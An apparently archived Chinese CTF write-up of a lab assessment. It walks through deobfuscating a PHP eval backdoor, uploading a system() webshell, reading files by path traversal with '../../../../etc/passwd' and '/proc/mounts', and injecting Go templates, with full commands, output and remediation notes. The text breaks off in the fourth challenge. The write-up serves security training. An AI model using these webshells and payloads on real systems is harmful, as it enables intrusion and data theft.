---
title: 训练营2期考核
author: 9ue33
blog_name: 9ue33's blog
blog_url: https://9ue33.github.io/
source_url: https://9ue33.github.io/post/%E8%AE%AD%E7%BB%83%E8%90%A52%E6%9C%9F%E8%80%83%E6%A0%B8
published_at: '2026-11-27'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- 靶场
- CTF
- 渗透测试
- 代码审计
- 反序列化
- IoT固件
- Pwn
summary: 训练营2期考核（三所出题）
license: 版权归原作者所有
content_hash: sha256:60b4af324eee80528f9f135f1851f0cb4547eb27c41b32fa0f4315a523dc9544
---

> **原文标题**：训练营2期考核
> **作者 / 博客**：9ue33（[9ue33's blog](https://9ue33.github.io/)）
> **原文链接**：<https://9ue33.github.io/post/%E8%AE%AD%E7%BB%83%E8%90%A52%E6%9C%9F%E8%80%83%E6%A0%B8>
> **发布日期**：2026-11-27 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这次考核一共十五台靶机，覆盖 Web 代码审计、反序列化、IoT 固件与 pwn。环境都在实验网段，所有请求绑定实验网卡 `10.0.0.180` 走实验室网关。下面按题目顺序记录，每题先给题目描述，再走完整条链。

| # | 靶机 | 突破点 |
| --- | --- | --- |
| 1 | `26.112.1.61` AuroraDrive | HTML 注释泄露遗留控制台，认证门后直接 `eval` |
| 2 | `26.112.1.62` 文件服务 API | ThinkPHP 报错枚举路由，上传接口无校验落地 webshell |
| 3 | `26.112.1.64` 陌陌交友 | 前端代码交出 API 清单，缩略图接口任意文件读取 |
| 4 | `26.112.1.66:8080` 汇智报表 | 源码硬编码口令，`text/template` 调导出方法注入命令 |
| 5 | `26.112.1.67:8080` 月报管理平台 | `TypeNameHandling.Auto` + `[OnDeserialized]` 回调 RCE |
| 6 | `26.112.1.63` FluxEdge CDN | uploads 日期目录里的遗留 webshell |
| 7 | `26.112.1.69` 智能门锁 | 静态 CGI 逆向，`name` 进 `system()`，`${IFS}` 注入 |
| 8 | `26.112.1.70` 摄像头 | `strcpy` 后解码造成的 `%00` 截断，`%2500` 绕 lighttpd |
| 9 | `26.112.1.68:8000` NoteVault | pickle 过滤器删字节，`BINUNICODE` 长度错位提权 |
| 10 | `26.112.1.65:8080` 飞驿快递 | 参数写进日志触发 Log4Shell，`ResourceRef` + EL 执行 |
| 11 | `26.112.1.75:3000` 网上商城 | SQL 注入 + `__proto__` 顶掉 VIP 判定 |
| 12 | `26.112.1.71:8080` NC-9090 | 长度未校验的 `memcpy`，`puts@got` 泄露后 ret2libc |
| 13 | `26.112.1.74` 合作伙伴门户 | 四位验证码爆破接管账号，存储型 XSS 劫持管理员 |
| 14 | `26.112.1.73:8080` 云枢网盘 | `searchBase` 名称跨越 lookup，Tomcat 工厂 XXE |
| 15 | `26.112.1.76:9060` NovaOps | 文档泄露默认口令，`nova-keytool` 一次性码打 `exec` |

## 第一台：AuroraDrive 遗留运维台（26.112.1.61）

> **题目**：某公司企业文档协作平台「AuroraDrive」（http://26.112.1.61）疑似遭受攻击，请分析出攻击链路并获取服务器权限。

这题表面是企业文档协作平台的官网，真正的入口藏在 HTML 注释里：一个“认证墙后面”的遗留运维控制台 `/shell.php`。它的源码用 manifest 分片、字符串反转、rot13、base64、zlib、XOR 叠了五层，但**没有任何一层依赖运行时状态**——全部可以离线还原。把最后一层剥开，认证门只是一个字符串比较，门后就是 `eval($_REQUEST['c'])`。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.61`（AuroraDrive） |
| 系统 | Debian 13 容器（Podman），Apache 2.4.68 + PHP 8.2.34 |
| 初始凭据 | 无 |
| 入口 | 首页注释泄露的 `/shell.php`（SOMA 0.9.7 remote console） |
| 关键点 | 多阶段 PHP 混淆、诱饵 token、`eval` 命令执行 |

### 1. 到达靶机：先确认走的是哪条路由

靶机在实验网段，本机默认路由走的是 Wi-Fi，直接 `curl` 只会得到超时；甚至扫描结果都会被链路中间设备带偏（曾把 `21/tcp` 报成 open，其实是假象）。把源地址绑到实验网卡后就正常了：

```bash
curl -sS --interface 10.0.0.180 -i http://26.112.1.61/
```

```
HTTP/1.1 200 OK
Server: Apache/2.4.68 (Debian)
X-Powered-By: PHP/8.2.34
Content-Type: text/html
```

全端口扫描也改用绑定源地址的 socket 做，结果只剩 80：

```python
import socket, concurrent.futures

SRC = ('10.0.0.180', 0)

def probe(p):
    s = socket.socket(); s.settimeout(1.5)
    try:
        s.bind(SRC); s.connect(('26.112.1.61', p)); return p
    except Exception:
        return None
    finally:
        s.close()

with concurrent.futures.ThreadPoolExecutor(max_workers=400) as ex:
    print([p for p in ex.map(probe, range(1, 65536)) if p])
# [80]
```

> 结论：先验证路由，再相信端口结论。`--interface <实验网卡IP>` 是本机访问这个靶场的固定姿势，后面所有请求都带上。

### 2. 侦察：注释里的 `/shell.php`

首页是一张纯静态宣传页，但源码里留了开发注释：

```html
<!--
  ============================================================
  [dev] internal notes - do NOT commit this file to public repo
    * legacy ops console still mounted at /shell.php (SOMA v0.9.7, auth-walled)
    * TODO(xiaowang, 2026-04): rotate the hardcoded key and remove
      the endpoint before the next SOC audit
    * staging db creds moved to vault -> see wiki page dev-ops/secrets
  ============================================================
-->
```

访问 `/shell.php` 不带任何 GET 参数时，脚本会 `highlight_file(__FILE__)` 把自身源码吐出来：

```bash
curl -sS --interface 10.0.0.180 http://26.112.1.61/shell.php -o shell.html
```

```php
if (count($_GET) === 0) { highlight_file(__FILE__); exit(0); }
```

也就是说，**这个“认证墙”本身先把源码送给了我们**。

### 3. 第一层：manifest 分片 + 反转 + rot13 + base64 + zlib

源码开头是一大段“混淆清单”：21 个随机三字符键的 base64 片段，随后按规则取其中一部分拼接：

```php
$__p = array( 'uXC' => '...', 'v5O' => '...', /* ... */ );
$__d = '';
foreach (array_keys($__p) as $__kk) {
    if (preg_match('/^[aeiou]/', $__kk)) { $__d .= $__p[$__kk]; }
}
$__d = strrev($__d);
$__f = 'str_' . 'rot13';
$__d = $__f($__d);
$__d = call_user_func('base64_' . 'de' . 'code', $__d);
$__d = gzinflate($__d);
eval($__d);
```

规则很直白：**键名以元音开头**的片段，按数组顺序拼接，然后反转 → rot13 → base64 解码 → `gzinflate`。注意顺序不能反，`strrev` 在 rot13 之前。

`highlight_file` 输出的是 HTML，先还原实体和标签，再离线跑同样的变换：

```python
import re, base64, codecs, zlib, html

t = html.unescape(open('shell.html', encoding='utf-8').read())
t = re.sub(r'<br\s*/?>', '\n', t)
t = re.sub(r'<[^>]+>', '', t)

blk = re.search(r'\$__p\s*=\s*array\((.*?)\n\);', t, re.S).group(1)
pairs = re.findall(r"'(\w+)'\s*=>\s*'([^']*)'", blk)

d = ''.join(v for k, v in pairs if re.match(r'^[aeiou]', k))
d = base64.b64decode(codecs.encode(d[::-1], 'rot13'))
print(zlib.decompress(d, -15).decode())
```

得到第二层：

```php
/* :: STAGE 2 :: */
$__q = array(
  'k5' => '...', 'k4' => '...', 'k0' => '...', /* ... k0 ~ k9 ... */
);
$__r = '';
for ($__i = 0; $__i < 10; $__i++) {
    if ($__i % 3 == 0) { $__r .= $__q['k' . (string)$__i]; }
}
$__r = base64_decode($__r);
$__o = '';
for ($__j = 0, $__n = strlen($__r); $__j < $__n; $__j++) {
    $__o .= $__r[$__j] ^ chr(0132);
}
eval($__o);
```

### 4. 第二层：`k0/k3/k6/k9` + base64 + 单字节 XOR

这一层规律同样固定：取键 `k0`、`k3`、`k6`、`k9` 拼接，base64 解码，再逐字节异或 `chr(0132)`。`0132` 是八进制，等于十进制 90，也就是 `0x5A`：

```python
q = dict(re.findall(r"'(k\d)'\s*=>\s*'([^']*)'", stage2))
r = base64.b64decode(''.join(q[f'k{i}'] for i in (0, 3, 6, 9)))
print(bytes(b ^ 0x5A for b in r).decode())
```

第三层是真正的业务逻辑，也是整道题的题眼：

```php
error_reporting(0);
$__t = isset($_REQUEST['token']) ? (string)$_REQUEST['token'] : '';
$__c = isset($_REQUEST['c']) ? (string)$_REQUEST['c'] : '';
if ($__t === 'adm1n#2026') { echo '<!-- legacy-auth: token rejected -->'; exit; }
if ($__t !== 'Xk9mQ2vF7d') { echo '<!-- gatekeeper: access denied -->'; exit; }
if ($__c !== '') { eval($__c); }
```

两层“认证”：

- `adm1n#2026` 是**诱饵**——看起来像管理口令，命中后直接 `exit`；
- 真正的 token 是 `Xk9mQ2vF7d`，比较通过后 `c` 参数原样进 `eval`。

### 5. 命令执行与 flag

```bash
curl -sS -G --interface 10.0.0.180 "http://26.112.1.61/shell.php" \
  --data-urlencode "token=Xk9mQ2vF7d" \
  --data-urlencode "c=system('id; hostname; uname -a; whoami');"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
6bb25dc4dfb4
Linux 6bb25dc4dfb4 7.0.0-44-generic #44-Ubuntu SMP PREEMPT_DYNAMIC Fri Nov  6 02:38:04 UTC 2026 x86_64 GNU/Linux
www-data
```

容器环境信息与目标文件：

```
Debian GNU/Linux 13 (trixie)
container=podman
/dev/nvme0n1p2 on /flag.txt type ext4 (ro,relatime)
```

`/flag.txt` 是宿主机文件系统以只读方式 bind mount 进容器的，权限 `644`，`www-data` 直接可读：

```bash
cat /flag.txt
```

```
flag{c47c83f6-4cc6-12fb-cb37-f3655****}
```

当前权限为容器内 `www-data`：`CapEff: 0`、无 `docker.sock` / `podman.sock`、`/root` 不可读，flag 本身就是这题的终点。全程只做读操作，没有落地任何文件。

### 收尾：这题考什么

一句话：**信息泄露给了入口，混淆只延缓了阅读速度，真正的漏洞是“认证门后直接 eval”。**

- 首页/静态资源里的开发注释是高价值情报，`/shell.php` 这种“遗留控制台”往往比主站更脆弱；
- 多层混淆只要不依赖随机数或运行时密钥，就能离线逐层还原；还原时严格按源码里的变换顺序执行；
- 认证逻辑要读完整：先出现的那个“管理口令”可能是 `exit` 诱饵，真正的比较在后面；
- `eval($_REQUEST[...])` 等于无过滤命令执行，拿到 token 后不需要再找上传或反序列化。

修复建议：删除或下线遗留运维控制台；任何 `eval/assert/create_function` 都不要接收请求参数；认证令牌不要硬编码在脚本里，且失败分支不要泄露“哪一步错了”；容器内不要以可读权限挂载宿主机敏感文件。

### 附录 A：踩过的坑

**坑 0 · 默认路由带偏了所有端口结论。**
不绑定源地址时 `curl` 超时，nmap 还把 `21/tcp` 报成 open（连上后 75 秒无 banner 才断开）。绑定 `10.0.0.180` 后全端口只剩 `80`。结论：多网卡/实验网环境，先确认出口，再扫端口。

**坑 1 · `highlight_file` 的输出是 HTML。**
`&gt;`、`&nbsp;`、`<br />` 会直接破坏正则和 base64。先 `html.unescape`，再把 `<br>` 换成换行、剥掉标签。

**坑 2 · `strrev` 与 `str_rot13` 的顺序。**
源码是先反转再 rot13。按直觉先 rot13 再反转，解出来是乱码——混淆链的顺序就是代码顺序，照抄即可。

**坑 3 · `gzinflate` 需要 raw deflate。**
Python 侧对应 `zlib.decompress(data, -15)`；用默认 wbits 会报 `incorrect header check`。

**坑 4 · `chr(0132)` 是八进制。**
PHP 里前导 0 表示八进制，`0132 = 90 = 0x5A`。误当成十进制 132 去异或，结果全是不可打印字节。

---

## 第二台：文件服务 API（26.112.1.62）

> **题目**：请对某公司上线的「文件服务 API」（http://26.112.1.62）进行渗透并获取服务器权限，找到并提交 flag 文件内容。

同一场考核的第二台，换成了 ThinkPHP 8.1.4 写的文件服务 API。全程只开放 80，没有账号密码，入口就是 `/api/File/upload` 这个上传接口——扩展名、内容、MIME 全不校验，PHP 直接落在 `public/uploads/` 并被解析，一个 webshell 就完成了从“接口”到“服务器权限”的跨越。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.62`（文件服务 API） |
| 系统 | Debian 容器，Apache 2.4.68 + PHP 8.2.34，ThinkPHP 8.1.4（多应用，debug 开启） |
| 初始凭据 | 无 |
| 入口 | `/api/File/upload` 不受限文件上传 |
| 关键点 | 报错差异枚举路由、上传目录可执行、flag 644 可读 |

### 1. 侦察：只有一个 80 的 demo-api

访问方式与第一台一致，必须绑定实验网卡源地址，否则包从 Wi-Fi 出去，只会超时：

```bash
curl -sS --interface 10.0.0.180 -i http://26.112.1.62/
```

```
HTTP/1.1 200 OK
Server: Apache/2.4.68 (Debian)
X-Powered-By: PHP/8.2.34
Content-Type: application/json; charset=utf-8

{"code":200,"msg":"success","data":{"name":"demo-api","version":"1.0.0","status":"running"}}
```

全端口扫描只剩 80（用第一台那段绑定源地址的 Python 脚本）；`/robots.txt` 是空的 `Disallow:`，没有目录线索。

这个站点的特征是**错误页极其大方**：框架把异常类、文件路径、代码片段全打在页面上。访问一个不存在的路由：

```bash
curl -sS --interface 10.0.0.180 http://26.112.1.62/api -o err.html
```

```
系统发生错误
#0  [0] HttpException in Controller.php line 108
控制器不存在:app\api\controller\Index
... /var/www/html/app/ExceptionHandle.php ...
```

页脚直接写着框架版本：

```
ThinkPHP V8.1.4
```

由此确认三件事：多应用结构（`app\<app>\controller\<Controller>`）、debug 开启、绝对路径 `/var/www/html`。后两点意味着**路由可以靠报错来枚举**——除了控制器异常，随便访问个 `/docs` 还会触发 `TemplateNotFoundException`，把 `app/index/route/app.php` 这种内部路径也吐出来。

### 2. 把报错当字典：枚举 app、控制器、动作

ThinkPHP 的异常信息有两种可区分的文案：

- `控制器不存在:app\api\controller\Xxx` —— 控制器不存在；
- `方法不存在:app\api\controller\File->xxx()` —— 控制器存在，动作不存在。

于是同一路径换个名字就能当存在性探测。先确认 `api` 这个应用和 `File` 控制器存在：

```
/api/File/zzqq   → 方法不存在:app\api\controller\File->zzqq()
/api/Index/zzqq  → 控制器不存在:app\api\controller\Index
```

控制器确定后，用常见动作名扫一遍，只有 `upload` 不是“方法不存在”：

```bash
for a in list read get download upload delete info write save mkdir rename; do
  curl -sS --interface 10.0.0.180 "http://26.112.1.62/api/File/$a" \
    | grep -q '方法不存在' || echo "HIT $a"
done
```

```
HIT upload
{"code":400,"msg":"no file uploaded"}
```

GET 请求也返回这句 JSON，说明 `upload` 不限制方法，只是没收到文件。整个应用就这一个控制器、一个可用动作——入口非常明确。

> 坑：脚本里判断“方法不存在”时，`curl` 的输出必须按 UTF-8 解码。Windows 下 `subprocess.run(text=True)` 会按 GBK 解码，字符串直接匹配不上，所有动作都会被误判成“存在”。

### 3. 上传点：扩展名、内容、MIME 全不校验

先传一个普通文本，确认落点和回显格式：

```bash
echo "hello" > t.txt
curl -sS --interface 10.0.0.180 -F "file=@t.txt" http://26.112.1.62/api/File/upload
```

```json
{"code":200,"msg":"success","data":{"url":"/uploads/t.txt","size":17}}
```

文件落在 `public/uploads/`，`/uploads/t.txt` 可以直接访问；目录本身是 403（关闭了索引），但具体文件可读。

再确认解析规则：传 `.php`、`.phtml`、`.php.jpg` 和一个带路径的文件名。

```bash
printf '<?php echo "PWN"; phpinfo(); ?>' > s.php
curl -sS --interface 10.0.0.180 -F "file=@s.php"                        http://26.112.1.62/api/File/upload
curl -sS --interface 10.0.0.180 -F "file=@s.php;filename=x.php.jpg"     http://26.112.1.62/api/File/upload
curl -sS --interface 10.0.0.180 -F "file=@s.php;filename=../../trav.php" http://26.112.1.62/api/File/upload
```

```
/uploads/s.php       → 200，响应体开头是 PWN，随后是 phpinfo 页面（被 PHP 执行）
/uploads/x.php.jpg   → 200，Content-Type: image/jpeg，内容原样返回（不解析）
/uploads/s.phtml     → 200，内容原样返回（Apache 只配了 .php）
/uploads/trav.php    → 文件名被 basename 化，穿越没有生效
```

结论：**不需要任何绕过技巧**。客户端文件名只取 basename，但扩展名和内容完全不管，`.php` 直接落进可执行目录；`.php.jpg` 这种“二次解析”假设在这里不成立，`.phtml` 也不行。

### 4. 从 webshell 到 flag

传一个小马，用 POST 传命令（避免 URL 编码干扰）：

```bash
cat > sh.php <<'PHP'
<?php if(isset($_REQUEST['c'])){ system($_REQUEST['c']." 2>&1"); } ?>
PHP
curl -sS --interface 10.0.0.180 -F "file=@sh.php;filename=sh.php" http://26.112.1.62/api/File/upload
curl -sS --interface 10.0.0.180 -X POST --data-urlencode "c=id; hostname; uname -a; pwd" http://26.112.1.62/uploads/sh.php
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
506b9b793217
Linux 506b9b793217 7.0.0-44-generic #44-Ubuntu SMP PREEMPT_DYNAMIC ...
/var/www/html/public/uploads
```

`/flag.txt` 就在根目录，`root:root 644`，`www-data` 直接可读：

```bash
curl -sS --interface 10.0.0.180 -X POST --data-urlencode "c=cat /flag.txt" http://26.112.1.62/uploads/sh.php
```

```
flag{5d0edd3d-f5be-e72c-7918-982ea218****}
```

顺手看了眼提权面：容器内没有 `sudo`，SUID 只有 `su/passwd/mount` 这些常规项，`/root` 不可读。flag 是 `644`，整条链在 `www-data` 就到终点，不需要再打容器逃逸。

### 收尾：这题考什么

一句话：**框架的报错就是路由字典，上传接口的白名单缺失就是 RCE。**

- 多应用框架的“控制器不存在 / 方法不存在”是两种不同异常，能直接当存在性探测，比目录爆破安静也准确；
- 文件服务类 API 的重点是上传动作：先看落点 URL，再验证解析规则（`.php` / `.phtml` / 双扩展名），别一上来就套绕过姿势；
- 上传目录允许执行 + 无扩展名校验，等于把 webshell 直接放进 Web 根；
- flag 权限经常是 644，先 `cat` 再考虑提权——本题 `www-data` 就是终点。

修复建议：上传接口按白名单校验扩展名与 MIME，重命名存储并去掉执行权限；上传目录放到 Web 根之外（或 `php_flag engine off`）；生产环境关闭 `app_debug` 与异常页回显；flag 等敏感文件不要以 644 挂进容器。

### 附录 B：踩过的坑

**坑 0 · 不绑定源地址，一切结论都是假的。**
默认路由走 Wi-Fi 时 `curl` 全超时，`tracert` 显示包直接进了公网骨干。绑定 `10.0.0.180` 后 0ms 可达。多网卡环境先 `curl --interface` 验证，再谈端口和漏洞。

**坑 1 · Windows 版 nmap 不能指定源地址。**
`-S`/`--interface` 在这台机器的 nmap 上不可用，全端口扫描改用 Python `socket.bind(('10.0.0.180', 0))` + 线程池，本机到靶机 0ms，65535 个端口几分钟跑完。

**坑 2 · 报错文案要用 UTF-8 解码。**
`subprocess.run(..., text=True)` 在中文 Windows 上按 GBK 解码响应，`方法不存在` 匹配不上，枚举脚本把所有动作都当成“存在”。显式 `r.stdout.decode('utf-8', 'replace')` 再判断。

**坑 3 · 双扩展名和 `.phtml` 都不解析。**
这题 Apache 只映射了 `.php`，`x.php.jpg` 以 `image/jpeg` 原样返回，`s.phtml` 也不执行。别把“常见绕过”当成必选项，先验证目标配置。

**坑 4 · 目录 403 不等于不可用。**
`/uploads/` 返回 403 只是禁止列目录，具体文件依然 200 可访问，上传回显里的 `url` 就是验证入口。

---

## 第三台：陌陌交友官网（26.112.1.64）

> **题目**：请对社交平台「陌陌交友」官网 http://26.112.1.64 进行渗透并获取服务器权限，找到并提交 flag 文件内容。

第三台是「陌陌交友」官网：前端 Vue SPA，后端 PHP，全端口只有 80。首页和列表接口都能匿名访问，但它真正的破绽在图片缩略图接口 `thumb/preview`——`img` 参数被直接拼进文件路径，既没有白名单也没有目录约束，`../../../../etc/passwd` 就能读。随后在 `/proc/mounts` 里看到宿主机把 flag 文件以只读方式挂进了容器根目录，直接读穿收工。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.64`（陌陌交友） |
| 系统 | Debian 容器，Apache 2.4.68 + PHP，DocumentRoot `/var/wwwroot/momo_html/public` |
| 初始凭据 | 无 |
| 入口 | `/index.php/thumb/preview?img=` 任意文件读取 |
| 关键点 | 前端 API 清单、路径穿越、`/proc/mounts` 定位 flag 挂载 |

### 1. 到达靶机：环境先启动，再绑源地址

这台机器的环境由考核平台按题启停。**没启动时不要下任何端口结论**：`26.112.1.64` 先是网关回 `无法访问目标主机`，后来变成纯超时，TCP 全端口也全是 filtered；环境启动后立刻变成 `TTL=63`、`<1ms`。

```bash
ping -n 2 -S 10.0.0.180 26.112.1.64
```

```
来自 26.112.1.64 的回复: 字节=32 时间<1ms TTL=63
来自 26.112.1.64 的回复: 字节=32 时间<1ms TTL=63
```

访问姿势和前两台一致，源地址固定绑实验网卡：

```bash
curl -sS --interface 10.0.0.180 -i http://26.112.1.64/
```

```
HTTP/1.1 200 OK
Server: Apache/2.4.68 (Debian)
Last-Modified: Wed, 25 Nov 2026 15:06:41 GMT
Content-Length: 733
Content-Type: text/html

<title>陌陌交友 - 遇见心动的TA</title>
<script src="/static/js/vue.global.prod.js"></script>
<script src="/static/js/app.js"></script>
```

全端口扫描沿用前两台的思路，只是把出口控制换成了 `IP_UNICAST_IF`（见附录 C 坑 1），结果仍然只有 80：

```python
import socket, struct

IP_UNICAST_IF = 31
IFINDEX = 4  # PowerShell: Get-NetAdapter -> 以太网

s = socket.socket()
s.setsockopt(socket.IPPROTO_IP, IP_UNICAST_IF, struct.pack('!I', IFINDEX))
s.settimeout(1)
s.connect(('26.112.1.64', 80))
```

### 2. 侦察：API 清单直接写在前端

首页是空壳 `<div id="app">`，所有逻辑都在 `/static/js/app.js`。这份前端代码把后端接口一次性列全了：

```bash
curl -sS --interface 10.0.0.180 http://26.112.1.64/static/js/app.js -o app.js
```

```js
const API = {
  portal: '/index.php/index/portal',
  cards: '/index.php/index/cards',
  moments: '/index.php/moment/list',
  thumb: '/index.php/thumb/preview',
  userLogin: '/index.php/user/login',
  userRegister: '/index.php/user/register',
  userProfile: '/index.php/user/profile',
  managerLogin: '/index.php/manager/login',
  managerDashboard: '/index.php/manager/dashboard',
  managerLogs: '/index.php/manager/logs',
  brandUpload: '/index.php/manager/uploadBrand',
  brand: '/index.php/download/brand',
  // ...
};
```

路由形态是 `/index.php/<模块>/<控制器>/<方法>`，典型 ThinkPHP 风格。逐个访问公开接口，`portal`/`cards`/`moments`/`vip` 都直接返回 JSON，无需登录：

```bash
curl -sS --interface 10.0.0.180 "http://26.112.1.64/index.php/index/portal"
```

```json
{"code":0,"data":{"banners":[{"id":1,"title":"遇见就在下一次心动",...}],
 "plans":[{"id":1,"name":"心动月卡","price":38,...}]}}
```

`thumb` 这个接口最值得注意：它接收一个文件名，返回文件内容（base64）。

```bash
curl -sS --interface 10.0.0.180 \
  "http://26.112.1.64/index.php/thumb/preview?img=banner/b01.png"
```

```json
{"code":0,"data":{"name":"b01.png","size":231381,"content":"iVBORw0KGgo..."}}
```

正常图片能读、返回 base64、`name` 就是传入的文件名——这说明参数没有经过任何路径规范化，值得直接试穿越。

### 3. 任意文件读取：`img` 参数直接拼路径

```bash
curl -sS --interface 10.0.0.180 \
  "http://26.112.1.64/index.php/thumb/preview?img=../../../../etc/passwd"
```

```json
{"code":0,"data":{"name":"passwd","size":894,"content":"cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb24..."}}
```

解码就是正常的 `/etc/passwd`：

```python
import json, base64
j = json.loads(resp)
print(base64.b64decode(j['data']['content']).decode())
```

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

两个细节决定了后续怎么读文件：

- **四层 `..` 正好到根**。说明基准目录深度是 4，正常图片目录是 `/var/wwwroot/momo_html/public`，`public → momo_html → wwwroot → var → /`。
- **绝对路径不行**。`?img=/etc/passwd` 返回 `{"code":404,"msg":"缩略图不存在"}`，因为实现是把参数直接拼在基准目录后面，前导 `/` 只是普通字符；只有相对穿越生效。

顺手读 Apache 配置确认站点根：

```bash
curl -sS --interface 10.0.0.180 \
  "http://26.112.1.64/index.php/thumb/preview?img=../../../../etc/apache2/sites-enabled/000-default.conf"
```

```apache
<VirtualHost *:80>
    ServerName momo-date.cn
    DocumentRoot /var/wwwroot/momo_html/public
    <Directory /var/wwwroot>
        Options -Indexes
        Require all denied
    </Directory>
</VirtualHost>
```

注意 `<Directory /var/wwwroot>` 是拒绝访问的——但这是 Apache 层的限制，PHP 的 `file_get_contents` 走的是文件系统权限，完全不受影响。

### 4. flag：`/proc/mounts` 里的只读 bind mount

先按常规路径试 `/flag`、`/flag.txt`、`/root/flag`，全部 404。容器题的 flag 往往不是固定名字，直接读 `/proc/mounts` 看挂了什么：

```bash
curl -sS --interface 10.0.0.180 \
  "http://26.112.1.64/index.php/thumb/preview?img=../../../../proc/mounts"
```

```
overlay / overlay rw,relatime,lowerdir=/var/lib/containers/storage/overlay/l/...
/dev/nvme0n1p2 /f17ag_sh26.txt ext4 ro,relatime 0 0
proc /proc proc rw,nosuid,nodev,noexec,relatime 0 0
```

第二行就是答案：宿主机磁盘 `/dev/nvme0n1p2` 被以只读方式挂到容器根目录，文件名是随机的 `f17ag_sh26.txt`。直接读：

```bash
curl -sS --interface 10.0.0.180 \
  "http://26.112.1.64/index.php/thumb/preview?img=../../../../f17ag_sh26.txt"
```

响应里的 `content` 解码后：

```
flag{427c6d10-6984-9fea-4c36-ee480a0185bb}
```

整条链只用了读取，没有往目标落地任何文件，也没有再打 `manager/uploadBrand` 那条上传线——flag 是 644 挂载，Web 进程直接可读，这题的终点就在这里。

### 收尾：这题考什么

一句话：**前端代码把接口交给你，文件名参数把文件系统交给你，`/proc/mounts` 把 flag 的位置交给你。**

- SPA 站点的第一手情报是 `/static/js/app.js`：接口、参数名、后台路径全在里面，比目录爆破快得多；
- “传文件名、返回内容”的接口（缩略图、附件预览、日志查看）是任意文件读取高发点，验证顺序是：正常文件 → 相对穿越 → 绝对路径；
- 绝对路径 404 不代表不能穿越，很多实现只是把参数拼在基准目录后面；用 `..` 层数把基准目录推回根即可；
- 容器题先看 `/proc/mounts`，flag 经常是宿主机文件以随机名字只读挂载，别在 `/flag.txt` 上死磕。

修复建议：`img` 参数只接受白名单文件名，拼接后 `realpath` 并校验前缀必须在资源目录内；读取接口只允许图片扩展名；容器内不要把宿主机敏感文件挂进 Web 根可达的位置。

### 附录 C：踩过的坑

**坑 0 · 环境没启动时，所有端口结论都是假的。**
靶机由平台按题启停。未启动时先回 `无法访问目标主机`，再变纯超时，TCP 全端口 filtered；启动后同一地址 0ms、`TTL=63`。先 `ping` 确认环境状态，再谈扫描。

**坑 1 · Windows 上只 `bind` 源地址不一定改变出口。**
路由按目的地址选，默认路由走 Wi-Fi，包带实验网卡源地址从 Wi-Fi 出去只会被丢。`curl` 用 `--interface 10.0.0.180` 足够；Python 扫描器用 `setsockopt(IPPROTO_IP, 31, struct.pack('!I', 4))`（`IP_UNICAST_IF`，4 是实验网卡接口索引）强制出口，实测稳定。

**坑 2 · 前导 `/` 的绝对路径读不到。**
`?img=/etc/passwd` 是 404，`?img=../../../../etc/passwd` 才成功。实现是字符串拼接而非路径解析，绝对路径会被当成“基准目录下的一个字面量文件名”。

**坑 3 · flag 名字是随机的。**
`/flag`、`/flag.txt`、`/root/flag.txt` 全部 404，实际挂载名是 `f17ag_sh26.txt`。先读 `/proc/mounts`（或 `/proc/self/mountinfo`），再按挂载点读文件。

---

## 第四台：汇智报表系统（26.112.1.66）

> **题目**：对汇智报表系统（http://26.112.1.66:8080）进行渗透并获取 `/flag`。附件：`hzreport-src-v2.zip`。

第四台是一道**源码审计题**：附件给了业务层代码，线上还多一个不开源的导出管线 `internal/export`。入口不是 Web 漏洞，而是 `store.go` 里硬编码的 `ops / Ops@2026`；真正的坑在模板预览接口——同一个渲染上下文里挂着一个会执行导出命令的方法 `Snapshot`，预览路径又没走 `/export` 的水印白名单，于是“水印参数”最终变成 root 命令注入。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.66:8080`（汇智报表） |
| 系统 | Go 1.21（无第三方依赖），容器内以 root 运行 |
| 初始凭据 | 源码硬编码 `ops / Ops@2026` |
| 入口 | `/login` → `/api/templates/preview` 模板注入 → 导出管线命令注入 |
| 关键点 | 源码审计、`text/template` 任意方法调用、校验只做在路由层、静态目录回显 |

### 1. 登录：凭据直接写在种子数据里

根路径 302 到 `/reports`，登录是服务端渲染页面：

```bash
curl -sS -i --interface 10.0.0.180 http://26.112.1.66:8080/
```

```
HTTP/1.1 302 Found
Location: /reports
```

```bash
curl -sS -i --interface 10.0.0.180 -c cj.txt \
  -d 'username=ops&password=Ops%402026' http://26.112.1.66:8080/login
```

```
HTTP/1.1 302 Found
Location: /reports
Set-Cookie: hz_sid=bc2375da1d89db6d7ad51d44c33133c1; Path=/; HttpOnly
```

这里没有任何爆破：`internal/store/store.go` 的 `Seed()` 里写着

```go
users = map[string]*User{
    "ops": {Name: "ops", Password: "Ops@2026", Dept: "运维部"},
}
```

会话是内存里的 `map[string]string`，`hz_sid` 是 16 字节随机 hex，伪造不了；但有源码就等于有口令。

### 2. 源码审计：从请求参数到 shell

`README.md` 明说 `internal/export`（含 `Snapshot`）、`configs/app.json`、`web/` 不在包里，缺的恰恰是最后一环。先把业务层读成一条链：

1. `internal/api/router.go:26` —— `/api/templates/preview` 指向 `templatePreview`；
2. `internal/render/notify.go` —— 用的是 **`text/template`**，不是 `html/template`：

```go
func ExecuteNotification(source string, ctx *RenderContext) (string, error) {
    tpl, err := template.New("notify").Parse(source)
    if err != nil { return "", err }
    var buf bytes.Buffer
    if err := tpl.Execute(&buf, ctx); err != nil { return "", err }
    return buf.String(), nil
}
```

3. `internal/api/handlers.go:163` —— 请求体里的 `body` 原样进 `Parse`，执行上下文是 `render.NewContext(user, rep)`；
4. `internal/render/context.go:29` —— 上下文上挂着一个导出方法：

```go
func (c *RenderContext) Snapshot(reportName, watermark string) (string, error) {
    return export.Snapshot(reportName, watermark)
}
```

Go 模板会把导出方法当函数调用，而 `(string, error)` 正好是模板引擎认可的两返回值签名，于是 `{{.Snapshot "a" "b"}}` 就能直达导出管线：

```
{{.Snapshot "ops-weekly" "probe1"}} → /tmp/snapshot-1795748340948972012.html
```

5. 关键的**校验位置**：`/export` 路由会先过水印白名单

```go
clean, err := sanitize.Watermark(r.FormValue("watermark"))
```

